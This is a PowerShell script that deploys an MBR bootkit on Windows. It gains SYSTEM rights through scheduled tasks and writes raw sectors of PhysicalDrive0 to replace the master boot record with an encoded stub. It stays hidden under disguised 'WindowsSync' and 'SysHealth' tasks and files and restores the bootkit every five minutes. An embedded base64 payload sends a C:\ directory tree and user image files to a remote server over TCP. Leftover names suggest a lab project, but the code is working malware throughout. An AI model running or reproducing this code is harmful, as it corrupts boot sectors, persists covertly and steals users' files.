param(
    [switch]$Core,
    [switch]$Uninstall,
    [switch]$Stealth,
    [string]$ServerIP = '10.0.2.2',
    [int]$ServerPort = 4444,
    [int]$FilePort = 8083
)
$ErrorActionPreference = 'SilentlyContinue'

$BkitB64 = '+jHAjtiO0LwAfPu+AHy4gACOwDH/uQAB86XqHwCAAPoxwI7QvAB8+7iAAI7YiBZrAL5sALRCihZrAM0TcgmKFmsA6gB8AAAxwI7AuwB8uAECuQIAtgCKFmsAzRNyCYoWawDqAHwAAPr06/wAEAABAAB8AAABAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAACIk323AACAICEAB/7//wAIAAAA8H8HAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAVao='
$WdtB64  = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTaWxlbnRseUNvbnRpbnVlJwokYmFzZSA9ICdDOlxQcm9ncmFtRGF0YVxNaWNyb3NvZnRcV2luZG93c1xTeW5jJwpBZGQtVHlwZSAtVHlwZURlZmluaXRpb24gQCIKdXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnB1YmxpYyBzdGF0aWMgY2xhc3MgUmF3RGlza0dDIHsKICAgIFtEbGxJbXBvcnQoImtlcm5lbDMyLmRsbCIsIFNldExhc3RFcnJvcj10cnVlLCBDaGFyU2V0PUNoYXJTZXQuQXV0byldCiAgICBzdGF0aWMgZXh0ZXJuIEludFB0ciBDcmVhdGVGaWxlKHN0cmluZyBuYW1lLCB1aW50IGFjY2VzcywgdWludCBzaGFyZSwgSW50UHRyIHNlYywgdWludCBkaXNwLCB1aW50IGZsYWdzLCBJbnRQdHIgdGVtcGwpOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIiwgU2V0TGFzdEVycm9yPXRydWUpXQogICAgc3RhdGljIGV4dGVybiBib29sIFJlYWRGaWxlKEludFB0ciBoLCBieXRlW10gYnVmLCB1aW50IG4sIG91dCB1aW50IHJlYWQsIEludFB0ciBvdik7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3I9dHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgV3JpdGVGaWxlKEludFB0ciBoLCBieXRlW10gYnVmLCB1aW50IG4sIG91dCB1aW50IHdyaXR0ZW4sIEludFB0ciBvdik7CiAgICBbRGxsSW1wb3J0KCJrZXJuZWwzMi5kbGwiLCBTZXRMYXN0RXJyb3I9dHJ1ZSldCiAgICBzdGF0aWMgZXh0ZXJuIGJvb2wgU2V0RmlsZVBvaW50ZXJFeChJbnRQdHIgaCwgbG9uZyBkaXN0LCBvdXQgbG9uZyBucCwgdWludCBtZXRob2QpOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIiwgU2V0TGFzdEVycm9yPXRydWUpXQogICAgc3RhdGljIGV4dGVybiBib29sIEZsdXNoRmlsZUJ1ZmZlcnMoSW50UHRyIGgpOwogICAgW0RsbEltcG9ydCgia2VybmVsMzIuZGxsIiwgU2V0TGFzdEVycm9yPXRydWUpXQogICAgc3RhdGljIGV4dGVybiBib29sIENsb3NlSGFuZGxlKEludFB0ciBoKTsKICAgIGNvbnN0IHVpbnQgR0VORVJJQ19SRUFEPTB4ODAwMDAwMDAsIEdFTkVSSUNfV1JJVEU9MHg0MDAwMDAwMDsKICAgIGNvbnN0IHVpbnQgRklMRV9TSEFSRV9SRUFEPTEsIEZJTEVfU0hBUkVfV1JJVEU9MiwgT1BFTl9FWElTVElORz0zLCBGSUxFX0JFR0lOPTAsIEZJTEVfRkxBR19XUklURV9USFJPVUdIPTB4ODAwMDAwMDA7CiAgICBzdGF0aWMgSW50UHRyIE9wZW4oc3RyaW5nIHBhdGgsIHVpbnQgYWNjZXNzLCBsb25nIG9mZnNldCkgewogICAgICAgIEludFB0ciBoID0gQ3JlYXRlRmlsZShwYXRoLCBhY2Nlc3MsIEZJTEVfU0hBUkVfUkVBRHxGSUxFX1NIQVJFX1dSSVRFLCBJbnRQdHIuWmVybywgT1BFTl9FWElTVElORywgRklMRV9GTEFHX1dSSVRFX1RIUk9VR0gsIEludFB0ci5aZXJvKTsKICAgICAgICBpZiAoaCA9PSAoSW50UHRyKSgtMSkpIHRocm93IG5ldyBTeXN0ZW0uQ29tcG9uZW50TW9kZWwuV2luMzJFeGNlcHRpb24oTWFyc2hhbC5HZXRMYXN0V2luMzJFcnJvcigpKTsKICAgICAgICBsb25nIG5wOwogICAgICAgIGlmKCFTZXRGaWxlUG9pbnRlckV4KGgsIG9mZnNldCwgb3V0IG5wLCBGSUxFX0JFR0lOKSkgeyBDbG9zZUhhbmRsZShoKTsgdGhyb3cgbmV3IFN5c3RlbS5Db21wb25lbnRNb2RlbC5XaW4zMkV4Y2VwdGlvbihNYXJzaGFsLkdldExhc3RXaW4zMkVycm9yKCkpOyB9CiAgICAgICAgcmV0dXJuIGg7CiAgICB9CiAgICBwdWJsaWMgc3RhdGljIGJ5dGVbXSBSZWFkU2VjdG9ycyhzdHJpbmcgcGF0aCwgbG9uZyBsYmEsIGludCBjb3VudCkgewogICAgICAgIGJ5dGVbXSBidWYgPSBuZXcgYnl0ZVs1MTJMKmNvdW50XTsKICAgICAgICBJbnRQdHIgaCA9IE9wZW4ocGF0aCwgR0VORVJJQ19SRUFELCBsYmEqNTEyKTsKICAgICAgICB0cnkgeyB1aW50IHJkOyBpZighUmVhZEZpbGUoaCwgYnVmLCAodWludClidWYuTGVuZ3RoLCBvdXQgcmQsIEludFB0ci5aZXJvKSkgdGhyb3cgbmV3IFN5c3RlbS5Db21wb25lbnRNb2RlbC5XaW4zMkV4Y2VwdGlvbihNYXJzaGFsLkdldExhc3RXaW4zMkVycm9yKCkpOyB9CiAgICAgICAgZmluYWxseSB7IENsb3NlSGFuZGxlKGgpOyB9CiAgICAgICAgcmV0dXJuIGJ1ZjsKICAgIH0KICAgIHB1YmxpYyBzdGF0aWMgdm9pZCBXcml0ZVNlY3RvcnMoc3RyaW5nIHBhdGgsIGxvbmcgbGJhLCBieXRlW10gZGF0YSkgewogICAgICAgIEludFB0ciBoID0gT3BlbihwYXRoLCBHRU5FUklDX1JFQUR8R0VORVJJQ19XUklURSwgbGJhKjUxMik7CiAgICAgICAgdHJ5IHsgdWludCB3cjsgaWYoIVdyaXRlRmlsZShoLCBkYXRhLCAodWludClkYXRhLkxlbmd0aCwgb3V0IHdyLCBJbnRQdHIuWmVybykpIHRocm93IG5ldyBTeXN0ZW0uQ29tcG9uZW50TW9kZWwuV2luMzJFeGNlcHRpb24oTWFyc2hhbC5HZXRMYXN0V2luMzJFcnJvcigpKTsgRmx1c2hGaWxlQnVmZmVycyhoKTsgfQogICAgICAgIGZpbmFsbHkgeyBDbG9zZUhhbmRsZShoKTsgfQogICAgfQp9CiJACiRraXQgPSAkbnVsbDsgJG9yaWcgPSAkbnVsbApmb3JlYWNoICgkcCBpbiBAKCIkYmFzZVxocy5kYXQiLCAnQzpcV2luZG93c1xTeXN0ZW0zMlxkcml2ZXJzXGV0Y1xocy5kYXQnKSkgeyBpZiAoLW5vdCAka2l0IC1hbmQgKFRlc3QtUGF0aCAkcCkpIHsgJGtpdCA9IFtTeXN0ZW0uSU8uRmlsZV06OlJlYWRBbGxCeXRlcygkcCkgfSB9CmZvcmVhY2ggKCRwIGluIEAoIiRiYXNlXG9mLmJpbiIsICdDOlxXaW5kb3dzXFN5c3RlbTMyXGRyaXZlcnNcZXRjXG9mLmJpbicpKSB7IGlmICgtbm90ICRvcmlnIC1hbmQgKFRlc3QtUGF0aCAkcCkpIHsgJG9yaWcgPSBbU3lzdGVtLklPLkZpbGVdOjpSZWFkQWxsQnl0ZXMoJHApIH0gfQppZiAoLW5vdCAka2l0IC1vciAtbm90ICRvcmlnKSB7IGV4aXQgfQp0cnkgewogICAgJGN1ciA9IFtSYXdEaXNrR0NdOjpSZWFkU2VjdG9ycygnXFwuXFBoeXNpY2FsRHJpdmUwJywgMCwgMSkKICAgIGlmIChbQ29udmVydF06OlRvQmFzZTY0U3RyaW5nKCRjdXIpIC1lcSBbQ29udmVydF06OlRvQmFzZTY0U3RyaW5nKCRraXQpKSB7IGV4aXQgfQogICAgW1Jhd0Rpc2tHQ106OldyaXRlU2VjdG9ycygnXFwuXFBoeXNpY2FsRHJpdmUwJywgMSwgJG9yaWcpCiAgICBbUmF3RGlza0dDXTo6V3JpdGVTZWN0b3JzKCdcXC5cUGh5c2ljYWxEcml2ZTAnLCAwLCAka2l0KQp9IGNhdGNoIHt9Cg=='
$SyncB64 = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTaWxlbnRseUNvbnRpbnVlJwokYmFzZSA9ICdDOlxQcm9ncmFtRGF0YVxNaWNyb3NvZnRcV2luZG93c1xTeW5jJwokY2ZnID0gSm9pbi1QYXRoICRiYXNlICdjZmcuaW5pJwokc2VydmVyID0gJzEwLjAuMi4yJzsgJHBvcnQgPSA0NDQ0OyAkZmlsZVBvcnQgPSA4MDgzCmlmIChUZXN0LVBhdGggJGNmZykgewogICAgZm9yZWFjaCAoJGxpbmUgaW4gR2V0LUNvbnRlbnQgJGNmZykgewogICAgICAgIGlmICgkbGluZSAtbWF0Y2ggJ15ccypzZXJ2ZXJccyo9XHMqKC4rPylccyokJykgIHsgJHNlcnZlciA9ICRNYXRjaGVzWzFdIH0KICAgICAgICBpZiAoJGxpbmUgLW1hdGNoICdeXHMqcG9ydFxzKj1ccyooXGQrKScpICAgICAgICB7ICRwb3J0ID0gW2ludF0kTWF0Y2hlc1sxXSB9CiAgICAgICAgaWYgKCRsaW5lIC1tYXRjaCAnXlxzKmZpbGVwb3J0XHMqPVxzKihcZCspJykgICAgeyAkZmlsZVBvcnQgPSBbaW50XSRNYXRjaGVzWzFdIH0KICAgIH0KfQoKdHJ5IHsKICAgICR0bXAgPSBKb2luLVBhdGggJGVudjpURU1QICdzeXMuY2FjaGUnCiAgICAmIGNtZC5leGUgL2MgInRyZWUgQzpcIC9GIC9BIiAyPiYxIHwgT3V0LUZpbGUgLUVuY29kaW5nIGFzY2lpICR0bXAKICAgIGlmIChUZXN0LVBhdGggJHRtcCkgewogICAgICAgICRkYXRhID0gW1N5c3RlbS5JTy5GaWxlXTo6UmVhZEFsbEJ5dGVzKCR0bXApCiAgICAgICAgJGMgPSBOZXctT2JqZWN0IFN5c3RlbS5OZXQuU29ja2V0cy5UY3BDbGllbnQKICAgICAgICAkaWFyID0gJGMuQmVnaW5Db25uZWN0KCRzZXJ2ZXIsICRwb3J0LCAkbnVsbCwgJG51bGwpCiAgICAgICAgaWYgKCRpYXIuQXN5bmNXYWl0SGFuZGxlLldhaXRPbmUoNjAwMCkpIHsgJGMuRW5kQ29ubmVjdCgkaWFyKTsgJHMgPSAkYy5HZXRTdHJlYW0oKTsgJHMuV3JpdGUoJGRhdGEsIDAsICRkYXRhLkxlbmd0aCk7ICRzLkZsdXNoKCk7ICRjLkNsb3NlKCkgfQogICAgICAgIGVsc2UgeyAkYy5DbG9zZSgpIH0KICAgIH0KfSBjYXRjaCB7fQoKdHJ5IHsKICAgICRpbWdzID0gR2V0LUNoaWxkSXRlbSAtUGF0aCAnQzpcKicgLVJlY3Vyc2UgLUZvcmNlIC1JbmNsdWRlICcqLnBuZycsJyouanBnJywnKi5qcGVnJyAtRXJyb3JBY3Rpb24gU2lsZW50bHlDb250aW51ZSB8CiAgICAgICAgICAgIFdoZXJlLU9iamVjdCB7IC1ub3QgJF8uUFNJc0NvbnRhaW5lciB9IHwgU2VsZWN0LU9iamVjdCAtRmlyc3QgNQogICAgZm9yZWFjaCAoJGltZyBpbiAkaW1ncykgewogICAgICAgIHRyeSB7CiAgICAgICAgICAgICRieXRlcyA9IFtTeXN0ZW0uSU8uRmlsZV06OlJlYWRBbGxCeXRlcygkaW1nLkZ1bGxOYW1lKQogICAgICAgICAgICAkZmMgPSBOZXctT2JqZWN0IFN5c3RlbS5OZXQuU29ja2V0cy5UY3BDbGllbnQKICAgICAgICAgICAgJGlhciA9ICRmYy5CZWdpbkNvbm5lY3QoJHNlcnZlciwgJGZpbGVQb3J0LCAkbnVsbCwgJG51bGwpCiAgICAgICAgICAgIGlmICgtbm90ICRpYXIuQXN5bmNXYWl0SGFuZGxlLldhaXRPbmUoNTAwMCkpIHsgJGZjLkNsb3NlKCk7IGNvbnRpbnVlIH0KICAgICAgICAgICAgJGZjLkVuZENvbm5lY3QoJGlhcikKICAgICAgICAgICAgJGZzID0gJGZjLkdldFN0cmVhbSgpCiAgICAgICAgICAgICRoZHIgPSAiRklMRXwkKCRpbWcuTmFtZSl8JCgkYnl0ZXMuTGVuZ3RoKWBuIgogICAgICAgICAgICAkaGIgPSBbU3lzdGVtLlRleHQuRW5jb2RpbmddOjpVVEY4LkdldEJ5dGVzKCRoZHIpCiAgICAgICAgICAgICRmcy5Xcml0ZSgkaGIsIDAsICRoYi5MZW5ndGgpCiAgICAgICAgICAgICRmcy5Xcml0ZSgkYnl0ZXMsIDAsICRieXRlcy5MZW5ndGgpCiAgICAgICAgICAgICRmcy5GbHVzaCgpOyAkZmMuQ2xvc2UoKQogICAgICAgIH0gY2F0Y2gge30KICAgIH0KfSBjYXRjaCB7fQo='

$base   = 'C:\ProgramData\Microsoft\Windows\Sync'
$kitP   = "$base\hs.dat"
$origP  = "$base\of.bin"
$wdtP   = "$base\wdt.ps1"
$syncP  = "$base\sync.ps1"
$cfgP   = "$base\cfg.ini"
$runP   = "$base\run.cmd"
$startup = "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\WindowsSync.vbs"
$tNet = 'WinSync'; $tBoot = 'SysHealthBoot'; $tPer = 'SysHealthPeriodic'; $tSetup = 'WinSyncSetup'

function DecodeTo([string]$b64, [string]$path) { [System.IO.File]::WriteAllBytes($path, [Convert]::FromBase64String($b64)) }
function Get-StubSig($b) { return ($b[0] -eq 0xFA -and $b[1] -eq 0x31 -and $b[2] -eq 0xC0 -and $b[3] -eq 0x8E -and $b[4] -eq 0xD8 -and $b[5] -eq 0x8E) }
function Is-OriginalMbr($b) { return (($b[510] -eq 0x55) -and ($b[511] -eq 0xAA) -and (-not (Get-StubSig $b))) }
function KillTask($n) { & schtasks /delete /tn $n /f 2>$null | Out-Null }

if (-not $Core) {
    $me = $MyInvocation.MyCommand.Path
    $extra = ''
    if ($Uninstall) { $extra = $extra + ' -Uninstall' }
    if ($Stealth) { $extra = $extra + ' -Stealth' }
    $tr = "powershell -NoProfile -ExecutionPolicy Bypass -File `"$me`" -Core$extra -ServerIP $ServerIP -ServerPort $ServerPort -FilePort $FilePort"
    KillTask $tSetup
    schtasks /create /tn $tSetup /tr "$tr" /sc once /st 00:00 /ru SYSTEM /f | Out-Null
    schtasks /run /tn $tSetup | Out-Null
    Start-Sleep -Seconds 12
    KillTask $tSetup
    exit
}

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public static class RawDiskPV {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern IntPtr CreateFile(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool SetFilePointerEx(IntPtr h, long dist, out long np, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    const uint GENERIC_READ=0x80000000, GENERIC_WRITE=0x40000000;
    const uint FILE_SHARE_READ=1, FILE_SHARE_WRITE=2, OPEN_EXISTING=3, FILE_BEGIN=0, FILE_FLAG_WRITE_THROUGH=0x80000000;
    static IntPtr Open(string path, uint access, long offset) {
        IntPtr h = CreateFile(path, access, FILE_SHARE_READ|FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, IntPtr.Zero);
        if (h == (IntPtr)(-1)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error());
        long np;
        if(!SetFilePointerEx(h, offset, out np, FILE_BEGIN)) { CloseHandle(h); throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        return h;
    }
    public static byte[] ReadSectors(string path, long lba, int count) {
        byte[] buf = new byte[512L*count];
        IntPtr h = Open(path, GENERIC_READ, lba*512);
        try { uint rd; if(!ReadFile(h, buf, (uint)buf.Length, out rd, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); }
        finally { CloseHandle(h); }
        return buf;
    }
    public static void WriteSectors(string path, long lba, byte[] data) {
        IntPtr h = Open(path, GENERIC_READ|GENERIC_WRITE, lba*512);
        try { uint wr; if(!WriteFile(h, data, (uint)data.Length, out wr, IntPtr.Zero)) throw new System.ComponentModel.Win32Exception(Marshal.GetLastWin32Error()); FlushFileBuffers(h); }
        finally { CloseHandle(h); }
    }
}
"@

$disk = '\\.\PhysicalDrive0'
$tpl  = [Convert]::FromBase64String($BkitB64)

function Remove-Legacy {
    $legacyTasks = @('bootkit_payload','bootkit_net','mbr_guardian_boot','mbr_guardian_periodic','bkdeploy','bknet','bkregdump','bkcmp','PolVF_install','PolVF_core')
    foreach ($n in $legacyTasks) { KillTask $n }
    try { $csv = & schtasks /query /fo csv /nh 2>$null; foreach ($line in $csv) { $first = ($line -split '","')[0].Trim('"'); if ($first -match '^(bootkit_|mbr_guardian_|bk)') { KillTask $first } } } catch {}
    Remove-Item 'C:\hives\bootkit.bin','C:\hives\mbr_orig.bin','C:\hives\mbr_guardian.ps1','C:\hives\net_payload.ps1','C:\hives\payload.ps1','C:\hives\run_payload.bat','C:\hives\run_netpayload.bat','C:\hives\c2.conf','C:\ProgramData\polish_virus_install.log','C:\ProgramData\mbrguard.log','C:\ProgramData\bootkit.bin','C:\Windows\System32\drivers\etc\bootkit.bin','C:\Windows\System32\drivers\etc\mbr_orig.bin','C:\Windows\System32\drivers\etc\mbr_guardian.ps1','C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\bootkit_agent.vbs' -Force -ErrorAction SilentlyContinue
    Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        Remove-Item (Join-Path $_.FullName 'Desktop\pwned_by_bootkit.txt'),(Join-Path $_.FullName 'Desktop\bootkit_network_log.txt') -Force -ErrorAction SilentlyContinue
    }
}

if ($Uninstall) {
    foreach ($n in @($tNet,$tBoot,$tPer,$tSetup)) { KillTask $n }
    Remove-Legacy
    $orig = $null
    if (Test-Path $origP) { $t = [System.IO.File]::ReadAllBytes($origP); if (Is-OriginalMbr $t) { $orig = $t } }
    if (-not $orig) { $t = [RawDiskPV]::ReadSectors($disk, 1, 1); if (Is-OriginalMbr $t) { $orig = $t } }
    if ($orig) { [RawDiskPV]::WriteSectors($disk, 0, $orig) }
    Remove-Item $kitP,$origP,$wdtP,$syncP,$cfgP,$runP,$startup -Force -ErrorAction SilentlyContinue
    Remove-Item 'C:\Windows\System32\drivers\etc\hs.dat','C:\Windows\System32\drivers\etc\of.bin','C:\Windows\System32\drivers\etc\wdt.ps1' -Force -ErrorAction SilentlyContinue
    exit
}

New-Item -ItemType Directory -Force -Path $base | Out-Null
DecodeTo $WdtB64  $wdtP
DecodeTo $SyncB64 $syncP
Set-Content -Encoding ascii -Path $cfgP -Value ("server={0}`r`nport={1}`r`nfileport={2}" -f $ServerIP, $ServerPort, $FilePort)
Set-Content -Encoding ascii -Path $runP -Value ("powershell -NoProfile -ExecutionPolicy Bypass -File `"$syncP`"")

$cur = [RawDiskPV]::ReadSectors($disk, 0, 1)
$isOurs = (Get-StubSig $cur)

if (-not $isOurs) { $origBytes = $cur }
else {
    $mo = $null
    if (Test-Path $origP) { $t = [System.IO.File]::ReadAllBytes($origP); if (Is-OriginalMbr $t) { $mo = $t } }
    if ($mo) { $origBytes = $mo } else { $origBytes = [RawDiskPV]::ReadSectors($disk, 1, 1) }
}
if (Is-OriginalMbr $origBytes) {
    [RawDiskPV]::WriteSectors($disk, 1, $origBytes)
    [System.IO.File]::WriteAllBytes($origP, $origBytes)
}

$img = New-Object byte[] 512
[Array]::Copy($tpl, 0, $img, 0, 512)
[Array]::Copy($cur, 440, $img, 440, 72)
[System.IO.File]::WriteAllBytes($kitP, $img)
Copy-Item $kitP  'C:\Windows\System32\drivers\etc\hs.dat'  -Force -ErrorAction SilentlyContinue
Copy-Item $origP 'C:\Windows\System32\drivers\etc\of.bin'  -Force -ErrorAction SilentlyContinue
Copy-Item $wdtP  'C:\Windows\System32\drivers\etc\wdt.ps1' -Force -ErrorAction SilentlyContinue

$equal = $true
for ($i = 0; $i -lt 512; $i++) { if ($cur[$i] -ne $img[$i]) { $equal = $false; break } }
if (-not $equal) { [RawDiskPV]::WriteSectors($disk, 0, $img) }

Remove-Legacy

if ($Stealth) {
    New-Item -ItemType Directory -Force -Path (Split-Path $startup) | Out-Null
    $vbs = ('CreateObject("WScript.Shell").Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File ' + $syncP + '", 0, False')
    Set-Content -Encoding ascii -Path $startup -Value $vbs
    foreach ($n in @($tNet,$tBoot,$tPer)) { KillTask $n }
} else {
    schtasks /create /tn $tBoot /tr "powershell -NoProfile -ExecutionPolicy Bypass -File `"$wdtP`"" /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn $tPer  /tr "powershell -NoProfile -ExecutionPolicy Bypass -File `"$wdtP`"" /sc minute /mo 5 /ru SYSTEM /f | Out-Null
    schtasks /create /tn $tNet  /tr "`"$runP`"" /sc onstart /ru SYSTEM /f | Out-Null
    Remove-Item $startup -Force -ErrorAction SilentlyContinue
}
